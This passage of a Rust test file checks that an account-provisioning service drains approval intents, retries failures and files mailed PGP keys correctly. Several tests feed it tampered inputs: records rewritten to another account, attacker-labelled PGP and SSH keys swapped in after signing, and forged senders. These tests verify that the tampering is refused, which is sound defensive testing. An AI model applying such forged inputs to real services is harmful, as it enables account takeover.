        "the failure names the key: {sent}"
    );
    assert!(
        body(&out).is_empty(),
        "a mailed failure is not printed as well: {}",
        body(&out)
    );

    // The member is live: the key is in the keyring and delivery works. What is
    // held back is the account record and the notice.
    let key = fix.dir.join("keyring/secretary.asc");
    let written = std::fs::metadata(&key)
        .expect("an approval that fails to publish still serves the key")
        .modified()
        .unwrap();
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "an approval whose publish failed is not finished"
    );
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());

    // The retry moves the backoff out of the way the way a real minute would. It
    // tries the publish again, reports nothing new, and leaves the key alone.
    fix.age_failures();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(
        fix.scripts_log().matches("publish-mail-key.sh").count(),
        2,
        "the publish is retried: {}",
        fix.scripts_log()
    );
    assert_eq!(
        std::fs::metadata(&key).unwrap().modified().unwrap(),
        written,
        "the keyring file was rewritten, which restarts the drift check's seven days"
    );
    assert_eq!(
        fix.intents().len(),
        1,
        "the intent stays until the publish succeeds"
    );
}

/// An application with no mail key is refused rather than approved into an
/// account whose mail bounces: delivery fails closed without a key.
#[test]
fn an_application_with_no_mail_key_is_refused() {
    let fix = Fix::new("no-mail-key");
    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    record["mail_keys"] = json!([]);
    std::fs::write(
        fix.dir.join(format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&record).unwrap(),
    )
    .unwrap();
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "an account with no mail key must not be made"
    );
    assert!(fix.sent().contains("no mail key"), "{}", fix.sent());
    assert_eq!(fix.intents().len(), 1, "the intent is left in place");
    assert!(
        !fix.dir.join("keyring/secretary.asc").exists(),
        "nothing was published for a keyless application"
    );
}

/// An application with no upload key is still built: mail is unconditional, and
/// the builder is what writes the member's address and allowance. The key file
/// is written only when the application carried one.
#[test]
fn an_approval_without_an_upload_key_still_builds_the_member() {
    let fix = Fix::new("mail-only");
    let record = fix.filed_with("secretary", "cash", &[("rail", "cash")], None, None);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    // The builder that writes the member's address and allowance ran, with no
    // key to build hosting from. That is the address path, which every member
    // takes, mail-only included, and it is where provision-member.sh restarts
    // smtpd; only the web lanes and the public tree wait on a key.
    assert!(
        fix.scripts_log().contains("provision-member.sh secretary"),
        "{}",
        fix.scripts_log()
    );
    assert_eq!(
        fix.scripts_log().matches("provision-member.sh").count(),
        1,
        "the builder runs once, address path included: {}",
        fix.scripts_log()
    );
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
    assert!(
        fix.names("keys").is_empty(),
        "no key, no key file: {:?}",
        fix.names("keys")
    );
    // No vhost files were written, so the web reload does not run and prints
    // nothing.
    assert!(
        !fix.scripts_log().contains("cron-apply.sh"),
        "a mail-only member has no web files to index: {}",
        fix.scripts_log()
    );
    // No upload key means no lane was written, so the record says nothing about
    // serving rather than claiming a lane is off.
    let account = stored_account(&fix, "secretary");
    assert_eq!(account.site_served, None);
    assert_eq!(account.capsule_served, None);
}

/// A retry completes after a run that died at the builder. The box holds the
/// account the first run made and the journal shows this application started it,
/// so the retry skips add-user.sh, which is not idempotent, and finishes.
#[test]
fn a_retried_approval_completes() {
    let fix = Fix::new("retry");
    // The first run's builder fails, leaving the account half-made: add-user.sh
    // ran and made the box account, no account.json exists, and the intent stays.
    fix.provision_fails();
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "the first run must fail at the builder"
    );
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());
    assert!(
        fix.passwd_file().contains("secretary:"),
        "the box should hold the name the first run made: {}",
        fix.passwd_file()
    );

    // The builder works on the retry; the box oracle and the journal say the
    // account is this application's, so add-user.sh is not run again. The
    // backoff is moved out of the way the way a real minute would.
    fix.age_failures();
    fix.provision_requires_key();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "the retry did not complete: {}",
        body(&out)
    );
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
    assert_eq!(
        fix.scripts_log().matches("add-user.sh").count(),
        1,
        "add-user.sh ran once, not once per pass: {}",
        fix.scripts_log()
    );
}

/// A failing intent is mailed once rather than every pass, and is not retried
/// again inside its backoff window. A stuck intent therefore costs the operator
/// one mail, not one a minute. The mail is the report, so the run prints nothing:
/// cron mails a job's output under a subject of its own, and that copy would be
/// the same news under a subject naming neither the component nor the event.
#[test]
fn a_failing_intent_reports_once_and_backs_off() {
    let fix = Fix::new("stuck");
    // An approve intent for an application that is not on disk: a failure the
    // drain cannot get past on its own.
    fix.decide("approve", "secretary");

    let first = fix.drain();
    assert!(first.status.success(), "{}", body(&first));
    let sent = fix.sent();
    assert!(
        sent.contains("Subject: kyriakon: control: drain failed"),
        "{sent}"
    );
    assert!(sent.contains("there is no application"), "{sent}");
    // The subject names the intent and the body says what to do about it, so the
    // mail is readable without the journal.
    assert!(sent.contains("what to do:"), "{sent}");
    assert!(sent.contains("run: kyriakon-control-drain"), "{sent}");
    assert_eq!(sent.matches("Subject:").count(), 1, "{}", body(&first));
    assert!(
        body(&first).is_empty(),
        "a mailed alert is not printed as well: {}",
        body(&first)
    );
    assert_eq!(
        fix.intents().len(),
        1,
        "the intent is left in place: {:?}",
        fix.intents()
    );
    assert!(fix.journal().contains("\"failed\""), "{}", fix.journal());

    // Inside the backoff window the intent is not retried and nothing is mailed.
    let second = fix.drain();
    assert!(second.status.success(), "{}", body(&second));
    assert!(
        body(&second).is_empty(),
        "a backed-off failure is silent: {}",
        body(&second)
    );
    assert_eq!(
        fix.sent().matches("Subject:").count(),
        1,
        "one mail, not one a pass"
    );
    assert_eq!(
        fix.journal().matches("\"failed\"").count(),
        1,
        "{}",
        fix.journal()
    );

    let third = fix.drain();
    assert!(
        body(&third).is_empty(),
        "still inside the minute: {}",
        body(&third)
    );
}

/// A drain that cannot mail its alert prints it instead, subject and all. The
/// fallback is what covers the day the mail path is the broken thing: cron still
/// mails what a job prints, so the operator gets the subject even when the
/// enqueuer is what failed.
#[test]
fn an_alert_the_box_cannot_mail_is_printed_instead() {
    let fix = Fix::new("no-mail");
    fix.enqueuer_fails();
    fix.decide("approve", "secretary");

    // The printed alert is the process's stderr, so this is one of the tests
    // that must drive the binary.
    let out = fix.drain_binary();
    assert!(out.status.success(), "{}", body(&out));
    let printed = String::from_utf8_lossy(&out.stderr);
    assert!(
        printed.contains("kyriakon: control: drain failed"),
        "{printed}"
    );
    assert!(printed.contains("there is no application"), "{printed}");
    assert!(printed.contains("could not be mailed"), "{printed}");
    assert!(
        String::from_utf8_lossy(&out.stdout).is_empty(),
        "the alert is one message: {}",
        body(&out)
    );
}

/// A box whose approval key is missing is misconfigured rather than idle. It is
/// mailed once under the same subject every drain failure carries, because a
/// silence here reads exactly like a drain with nothing to do.
#[test]
fn a_missing_approval_key_is_mailed_as_the_drains_own_configuration() {
    let fix = Fix::new("nokey");
    fix.file_application(&fix.filed("secretary", "cash", &[("rail", "cash")]));
    std::fs::remove_file(fix.path("key")).unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let sent = fix.sent();
    assert!(
        sent.contains("Subject: kyriakon: control: drain failed"),
        "{sent}"
    );
    assert!(sent.contains("its own configuration"), "{sent}");
    assert_eq!(sent.matches("Subject:").count(), 1, "{}", body(&out));
    assert!(
        body(&out).is_empty(),
        "mailed, so not printed: {}",
        body(&out)
    );
}

/// An approval whose username is already on the box without this application
/// having started it is refused rather than adopting somebody else's account,
/// and the refusal names the name and leaves the intent in place.
#[test]
fn an_approval_for_a_name_the_box_already_has_is_refused() {
    let fix = Fix::new("taken");
    fix.set_passwd("secretary:x:1000:1000::/home/secretary:/sbin/nologin\n");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "an account the application did not make must not be adopted"
    );
    // The refusal is mailed, and it names the name: which account is which is the
    // operator's decision, so the mail says which name is in use. Nothing is
    // printed for a failure that was mailed.
    let sent = fix.sent();
    assert!(
        sent.contains("Subject: kyriakon: control: drain failed")
            && sent.contains("secretary")
            && sent.contains("in use"),
        "the refusal names what it found: {sent}"
    );
    assert!(
        body(&out).is_empty(),
        "mailed, so not printed: {}",
        body(&out)
    );
    // Nothing was run against the box's account: no add-user, no builder, no
    // release.
    assert!(fix.scripts_log().is_empty(), "{}", fix.scripts_log());
    assert!(
        fix.passwd_file().contains("secretary:"),
        "the box account is untouched"
    );
    assert_eq!(fix.intents().len(), 1, "the intent is left in place");
}

/// The purge leaves a name the box holds alone, whether or not this service
/// wrote a record for it, and clears the declined application away.
#[test]
fn a_purge_leaves_a_name_the_box_holds_alone() {
    let fix = Fix::new("purge-box");
    fix.set_passwd("secretary:x:1000:1000::/home/secretary:/sbin/nologin\n");
    let declined = json!({
        "username": "secretary",
        "status_token": TOKEN,
        "filed_at": "2026-08-01T09:00:00Z",
        "front_end": "web",
        "stage": "declined: no reason given",
        "decided_at": "2026-09-01T00:00:00Z",
        "answers": {},
        "mail_keys": [],
        "rail": "cash",
        "no_charge": false,
        "acceptances": [],
        "question_list": "2026-08-01 abc1234",
    });
    std::fs::write(
        fix.dir.join(format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&declined).unwrap(),
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!fix
        .dir
        .join(format!("store/applications/{TOKEN}.json"))
        .exists());
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "the box account's name was released: {}",
        fix.scripts_log()
    );
    assert!(
        fix.passwd_file().contains("secretary:"),
        "the box account is untouched"
    );
}

/// A filed application journals its one `review-sent` line before the send and
/// settles with the remove alone; the settlement must not append a second line
/// for the same application.
#[test]
fn a_filed_application_journals_one_review_line() {
    let fix = Fix::new("review-once");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
    assert_eq!(
        fix.journal().matches("\"outcome\":\"review-sent\"").count(),
        1,
        "the settlement appended the review line a second time: {}",
        fix.journal()
    );
    assert_eq!(
        fix.sent()
            .matches("Subject: kyriakon: control: application filed")
            .count(),
        1,
        "the review was sent twice: {}",
        fix.sent()
    );
}

/// A decision intent with no signature, and one whose signature is over another
/// action, are both refused: `intents/` belongs to the unprivileged half, so an
/// unsigned decision would be root provisioning driven by a file it wrote.
#[test]
fn a_decision_without_a_good_signature_is_refused() {
    let fix = Fix::new("unsigned");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());

    // No action and no signature at all.
    let id = ulid();
    fix.write_intent(
        &id,
        &json!({
            "id": id, "kind": "approve", "filed_at": "2026-10-02T09:00:00Z",
            "application": {"username": "secretary", "status_token": TOKEN},
        }),
    );
    assert!(fix.drain().status.success());
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "an unsigned decision must not provision anything"
    );

    // A signature over a different action than the kind carries.
    let id = ulid();
    fix.write_intent(
        &id,
        &json!({
            "id": id, "kind": "approve", "filed_at": "2026-10-02T09:00:00Z",
            "application": {"username": "secretary", "status_token": TOKEN},
            "action": "decline", "sig": fix.sign_action("decline"),
        }),
    );
    assert!(fix.drain().status.success());
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "a signature over the wrong action must not decide the application"
    );
    // Both are left in place, not silently dropped.
    assert_eq!(fix.intents().len(), 2, "{:?}", fix.intents());
}

/// A decision whose intent names an account the signed record does not is
/// refused: the signature covers the record's name, and the approval installs
/// only the account the record names.
#[test]
fn a_decision_naming_another_account_than_the_record_is_refused() {
    let fix = Fix::new("decision-other-name");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    let sig = fix.sign_action("approve");
    fix.write_decision("approve", "approve", &sig, "www");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/www").exists(),
        "an intent naming another account provisioned it"
    );
    assert!(
        fix.failed_note()
            .contains("the intent's username is not the application's"),
        "{}",
        fix.failed_note()
    );
    assert_eq!(fix.intents().len(), 1, "the decision was dropped, not left");
}

/// The record's username is in the signed payload, so rewriting it after the
/// review mail cannot point a signature at another account.
#[test]
fn a_record_rewritten_to_another_account_after_signing_is_refused() {
    let fix = Fix::new("decision-record-name");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    let sig = fix.sign_action("approve");
    fix.amend_application(TOKEN, |record| {
        record["username"] = json!("www");
    });
    fix.write_decision("approve", "approve", &sig, "www");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/www").exists(),
        "a rewritten record installed another account"
    );
    assert!(
        fix.failed_note().contains("signature does not verify"),
        "{}",
        fix.failed_note()
    );
}

/// The key material is hashed into the signed payload, so a mail or upload key
/// swapped after the review mail is refused rather than installed.
#[test]
fn a_key_swapped_after_signing_is_refused() {
    let fix = Fix::new("decision-key-swap");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    let sig = fix.sign_action("approve");
    fix.amend_application(TOKEN, |record| {
        record["mail_keys"][0]["material"] = json!(
            "-----BEGIN PGP PUBLIC KEY BLOCK-----\nattacker\n-----END PGP PUBLIC KEY BLOCK-----"
        );
    });
    fix.write_decision("approve", "approve", &sig, "secretary");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "a swapped key approval made the account"
    );
    assert!(
        !fix.dir.join("keyring/secretary.asc").exists(),
        "a swapped key reached the keyring"
    );
    assert!(
        fix.failed_note().contains("signature does not verify"),
        "{}",
        fix.failed_note()
    );
}

/// A mail key the shared check cannot frame is refused at approval rather than
/// handed to the encryptor, even though the signature covers the material.
#[test]
fn an_unframeable_mail_key_is_refused_at_approval() {
    let fix = Fix::new("decision-bad-key");
    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    record["mail_keys"][0]["material"] = json!("not a key");
    fix.rewrite_record(&record);
    fix.file_application(&record);
    let sig = fix.sign_action("approve");
    fix.write_decision("approve", "approve", &sig, "secretary");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "an unframeable key approval made the account"
    );
    assert!(
        !fix.dir.join("keyring/secretary.asc").exists(),
        "an unframeable key reached the keyring"
    );
    assert!(
        fix.failed_note()
            .contains("not an armoured PGP public key block"),
        "{}",
        fix.failed_note()
    );
}

/// A retry is bound to the name the journal's `applying` line recorded. A
/// record rewritten to another account after an approval began is refused
/// before any gate the first line would excuse.
#[test]
fn a_retry_naming_another_account_than_the_journal_is_refused() {
    let fix = Fix::new("decision-retry-name");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    // The earlier pass journalled that this application's approval began under
    // `secretary`, before it could finish.
    std::fs::write(
        fix.path("store/journal.jsonl"),
        format!(
            "{{\"version\":1,\"at\":\"2026-10-02T09:00:00Z\",\"intent\":\"01H\",\"kind\":\"approve\",\"release\":\"test\",\"application\":{{\"username\":\"secretary\",\"status_token\":\"{TOKEN}\"}},\"outcome\":\"applying\"}}\n"
        ),
    )
    .unwrap();
    fix.amend_application(TOKEN, |record| {
        record["username"] = json!("www");
    });
    // Signed over the rewritten record, so the signature itself verifies: the
    // refusal must be the journal's name, not the payload.
    let sig = fix.sign_action("approve");
    fix.write_decision("approve", "approve", &sig, "www");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/www").exists(),
        "a retry under a rewritten name provisioned that account"
    );
    assert!(
        fix.failed_note()
            .contains("approval began for secretary, not www"),
        "{}",
        fix.failed_note()
    );
}

/// Every field the approval acts on is in the signed payload, so rewriting one
/// after the review mail is refused: a no-charge flip, a rail change, an own
/// domain, an outside address or an answer.
#[test]
fn a_decision_is_refused_when_an_acted_on_field_changes_after_signing() {
    type Amendment = fn(&mut Value);
    let cases: &[(&str, Amendment)] = &[
        ("no-charge", |record| record["no_charge"] = json!(true)),
        ("rail", |record| record["rail"] = json!("monero")),
        ("domain", |record| {
            record["domain"] = json!("attacker.example")
        }),
        ("outside-address", |record| {
            record["outside_address"] = json!("attacker@example.invalid")
        }),
        ("answer", |record| {
            record["answers"]["intended_use"] = json!("changed")
        }),
    ];
    for (name, amend) in cases {
        let fix = Fix::new(&format!("decision-field-{name}"));
        let record = fix.filed(
            "secretary",
            "cash",
            &[("rail", "cash"), ("intended_use", "parish mail")],
        );
        fix.file_application(&record);
        let sig = fix.sign_action("approve");
        fix.amend_application(TOKEN, amend);
        fix.write_decision("approve", "approve", &sig, "secretary");

        let out = fix.drain();
        assert!(out.status.success(), "{name}: {}", body(&out));
        assert!(
            !fix.dir.join("store/accounts/secretary").exists(),
            "{name} installed an account"
        );
        assert!(
            fix.failed_note().contains("signature does not verify"),
            "{name}: {}",
            fix.failed_note()
        );
    }
}

/// A body's name and mailboxes are answers, so rewriting one after the review
/// mail is refused like any other answer.
#[test]
fn a_group_name_rewritten_after_signing_is_refused() {
    let fix = Fix::new("decision-group-name");
    let record = fix.filed_body("warden");
    fix.file_application(&record);
    let sig = fix.sign_action("approve");
    fix.amend_application(TOKEN, |record| {
        record["answers"]["body_name"] = json!("Another Body");
    });
    fix.write_decision("approve", "approve", &sig, "warden");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/parish-secretary").exists(),
        "a rewritten body name provisioned its mailboxes"
    );
    assert!(
        fix.failed_note().contains("signature does not verify"),
        "{}",
        fix.failed_note()
    );
}

/// An upload key swapped after the review mail is refused too: the second
/// half of acceptance bullet 3, beside the mail-key case.
#[test]
fn an_upload_key_swapped_after_signing_is_refused() {
    let fix = Fix::new("decision-upload-swap");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    let sig = fix.sign_action("approve");
    fix.amend_application(TOKEN, |record| {
        record["upload_key"]["material"] =
            json!("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIC8/SUu2lnIAFkRytmZk7asMnIq2CSi6JjtU1QOlGqRj attacker@example");
    });
    fix.write_decision("approve", "approve", &sig, "secretary");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "a swapped upload key approval made the account"
    );
    assert!(
        !fix.dir.join("store/keys/secretary.pub").exists(),
        "a swapped upload key was written"
    );
    assert!(
        fix.failed_note().contains("signature does not verify"),
        "{}",
        fix.failed_note()
    );
}

/// The reserved-name gate is armed on a retry: a name reserved after the
/// approval's `applying` line was written is refused rather than skipped.
#[test]
fn a_retry_for_a_name_reserved_since_the_line_was_written_is_refused() {
    let fix = Fix::new("decision-retry-gate");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    std::fs::write(
        fix.path("store/journal.jsonl"),
        format!(
            "{{\"version\":1,\"at\":\"2026-10-02T09:00:00Z\",\"intent\":\"01H\",\"kind\":\"approve\",\"release\":\"test\",\"application\":{{\"username\":\"secretary\",\"status_token\":\"{TOKEN}\"}},\"outcome\":\"applying\"}}\n"
        ),
    )
    .unwrap();
    fix.reserve("secretary");
    let sig = fix.sign_action("approve");
    fix.write_decision("approve", "approve", &sig, "secretary");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "a retry skipped the reserved-name gate"
    );
    assert!(
        !fix.passwd_file().contains("secretary:"),
        "a retry skipped the reserved-name gate and made the account: {}",
        fix.passwd_file()
    );
    assert!(
        fix.failed_note().contains("held back"),
        "{}",
        fix.failed_note()
    );
}

/// The record the drain rewrites stays readable by the handler: it keeps the
/// mode and the owner of the directory the handler owns, so the status link goes
/// on answering for its seven days.
#[test]
fn a_decided_record_keeps_the_handler_directorys_owner_and_mode() {
    let fix = Fix::new("owner");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());

    let file = std::fs::metadata(fix.dir.join(format!("store/applications/{TOKEN}.json"))).unwrap();
    let dir = std::fs::metadata(fix.dir.join("store/applications")).unwrap();
    assert_eq!(file.mode() & 0o777, 0o600, "the record stays 0600");
    assert_eq!(
        file.uid(),
        dir.uid(),
        "and owned like the directory it lives in"
    );
    assert_eq!(
        file.gid(),
        dir.gid(),
        "and its group is the directory's group"
    );
}

/// The purge clears a declined application away but never releases a username a
/// live account holds: the front end does not check whether a name is taken, so
/// an approved account and a declined application can share one.
#[test]
fn a_purge_never_releases_a_name_an_account_holds() {
    let fix = Fix::new("collision");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());

    // A second application for the same username, for another token, declined a
    // week and more ago.
    let declined = json!({
        "username": "secretary",
        "status_token": OTHER_TOKEN,
        "filed_at": "2026-08-01T09:00:00Z",
        "front_end": "web",
        "stage": "declined: no reason given",
        "decided_at": "2026-09-01T00:00:00Z",
        "answers": {},
        "mail_keys": [],
        "rail": "cash",
        "no_charge": false,
        "acceptances": [],
        "question_list": "2026-08-01 abc1234",
    });
    std::fs::write(
        fix.dir
            .join(format!("store/applications/{OTHER_TOKEN}.json")),
        serde_json::to_vec_pretty(&declined).unwrap(),
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    // The declined application is cleared away, the live account is untouched,
    // and no release script ran for a name that is in use.
    assert!(!fix
        .dir
        .join(format!("store/applications/{OTHER_TOKEN}.json"))
        .exists());
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "a live account's name was released: {}",
        fix.scripts_log()
    );
}

/// The review email is the only copy of the answers and of the links, and the
/// marker that stops a second one is written before the send. A send that
/// returns an error is not a crash, so the next pass must send it, and must not
/// send a second copy once one has gone.
#[test]
fn a_review_email_that_could_not_be_sent_goes_on_the_next_pass() {
    let fix = Fix::new("review-retry");
    fix.enqueuer_fails();
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    fix.drain();

    assert!(fix.journal().contains("review-sent"), "{}", fix.journal());
    assert!(
        fix.sent().is_empty(),
        "the box could not mail, so nothing was sent: {}",
        fix.sent()
    );
    assert_eq!(
        fix.intents().len(),
        1,
        "the intent is left in place: {:?}",
        fix.intents()
    );

    // The mail path works again, and the backoff is what holds the retry back.
    fix.enqueuer_works();
    fix.age_failures();
    fix.drain();
    assert!(
        fix.sent().contains("secretary"),
        "the review email went out on the retry: {}",
        fix.sent()
    );
    assert_eq!(
        fix.intents().len(),
        0,
        "and the intent is cleared: {:?}",
        fix.intents()
    );

    // A re-filed application is not mailed a second time.
    fix.file_application(&record);
    fix.drain();
    assert_eq!(
        fix.sent().matches("Subject:").count(),
        1,
        "one review email per application: {}",
        fix.sent()
    );
}

/// A decline's own record is what stops a second mail, and it is written after
/// the send, so a send that failed cannot leave a decision saying the applicant
/// had been told when nothing reached them.
#[test]
fn a_decline_that_could_not_be_sent_goes_on_the_next_pass() {
    let fix = Fix::new("decline-retry");
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    fix.drain();
    fix.decide("decline", "secretary");
    fix.enqueuer_fails();
    fix.drain();

    let app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert!(
        app["decided_at"].is_null(),
        "nothing claims the applicant was told: {app}"
    );
    assert_eq!(
        fix.intents().len(),
        1,
        "the intent is left in place: {:?}",
        fix.intents()
    );

    fix.enqueuer_works();
    fix.age_failures();
    fix.drain();
    assert!(
        fix.sent().contains("was declined"),
        "the notice went out on the retry: {}",
        fix.sent()
    );
    let app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert!(
        !app["decided_at"].is_null(),
        "and the decision is recorded after it: {app}"
    );
    assert_eq!(
        fix.intents().len(),
        0,
        "the intent is cleared: {:?}",
        fix.intents()
    );
}

// --- the apply@ key spool ------------------------------------------------

/// A key mailed to apply@ is filed against the draft its subject names, with
/// the fingerprint and verdict the handler would have recorded, and the spool
/// is empty afterwards. The address page has been answered, so the mail route
/// accepts the token as the capability; an empty answer records no reply
/// address.
#[test]
fn a_mailed_key_is_filed_against_the_draft_and_the_spool_empties() {
    let fix = Fix::new("mail-key");
    fix.write_draft(
        TOKEN,
        &[
            ("username", "secretary"),
            ("whose", "person"),
            ("address_outside", ""),
        ],
    );
    fix.mail("one", "applicant@example.invalid", TOKEN, GOOD_KEY);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.names("mail/new").is_empty(), "the spool is drained");

    let draft: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    let key = &draft["mail_keys"][0];
    assert_eq!(key["mailbox"], "secretary");
    assert!(
        !key["fingerprint"].as_str().unwrap_or_default().is_empty(),
        "the fingerprint is computed over the mailed material: {draft}"
    );
    assert!(
        !key["verdict"].as_str().unwrap_or_default().is_empty(),
        "the verdict is recorded: {draft}"
    );
}

/// A key mailed before the address page has no answer to work from, and filing
/// it would let the capsule skip the key page the applicant never saw. The
/// spool is drained and the draft keeps no key; the capsule still asks.
#[test]
fn a_mailed_key_before_the_address_page_is_not_filed() {
    let fix = Fix::new("mail-key-before-address");
    fix.write_draft(TOKEN, &[("username", "secretary"), ("whose", "person")]);
    fix.mail("one", "applicant@example.invalid", TOKEN, GOOD_KEY);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.names("mail/new").is_empty(), "the spool is drained");
    let draft: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    assert!(
        draft["mail_keys"]
            .as_array()
            .is_none_or(|keys| keys.is_empty()),
        "a key was filed before the address page: {draft}"
    );
    assert!(
        fix.sent().is_empty(),
        "there is no address to answer: {}",
        fix.sent()
    );
}

/// The token in the Subject is the capability: `smtpd` authenticates neither
/// the envelope sender nor the From header, so a From comparison would be a
/// pretence. Any sender holding the token files the key once the address page
/// is answered; a second key is still refused by the one-key rule, and the
/// refusal goes to the recorded address rather than the sender.
#[test]
fn a_mailed_key_is_authorised_by_the_token_not_the_sender() {
    let fix = Fix::new("mail-key-token");
    fix.write_draft(
        TOKEN,
        &[
            ("username", "secretary"),
            ("whose", "person"),
            ("address_outside", "applicant@example.invalid"),
        ],
    );
    fix.mail("one", "attacker@example.invalid", TOKEN, GOOD_KEY);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let filed: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    let key = filed["mail_keys"][0].clone();
    assert_eq!(key["mailbox"], "secretary");
    assert!(
        fix.sent().is_empty(),
        "the token holder is not answered: {}",
        fix.sent()
    );

    const OTHER_KEY: &str = "-----BEGIN PGP PUBLIC KEY BLOCK-----\n\n\
                             mAYEAAAAABK4BgQAAAAAEQ==\n\
                             -----END PGP PUBLIC KEY BLOCK-----\n";
    fix.mail("two", "attacker@example.invalid", TOKEN, OTHER_KEY);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let after: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    assert_eq!(after["mail_keys"], json!([key]), "the key was replaced");
    assert!(
        fix.sent().contains("already filed"),
        "the refusal is not the one-key rule: {}",
        fix.sent()
    );
    assert!(
        fix.sent().contains("To: applicant@example.invalid"),
        "the refusal goes to the recorded address, not the sender: {}",
        fix.sent()
    );
}

/// A draft holds one key per mailbox: a second mailed key is refused rather than
/// replacing the first. The address answer is empty, so there is no address to
/// answer and the forged sender gets no mail back.
#[test]
fn a_second_mailed_key_does_not_replace_the_first() {
    let fix = Fix::new("mail-key-second");
    fix.write_draft(
        TOKEN,
        &[
            ("username", "secretary"),
            ("whose", "person"),
            ("address_outside", ""),
        ],
    );
    fix.mail("one", "applicant@example.invalid", TOKEN, GOOD_KEY);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let before: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    let key = before["mail_keys"][0].clone();

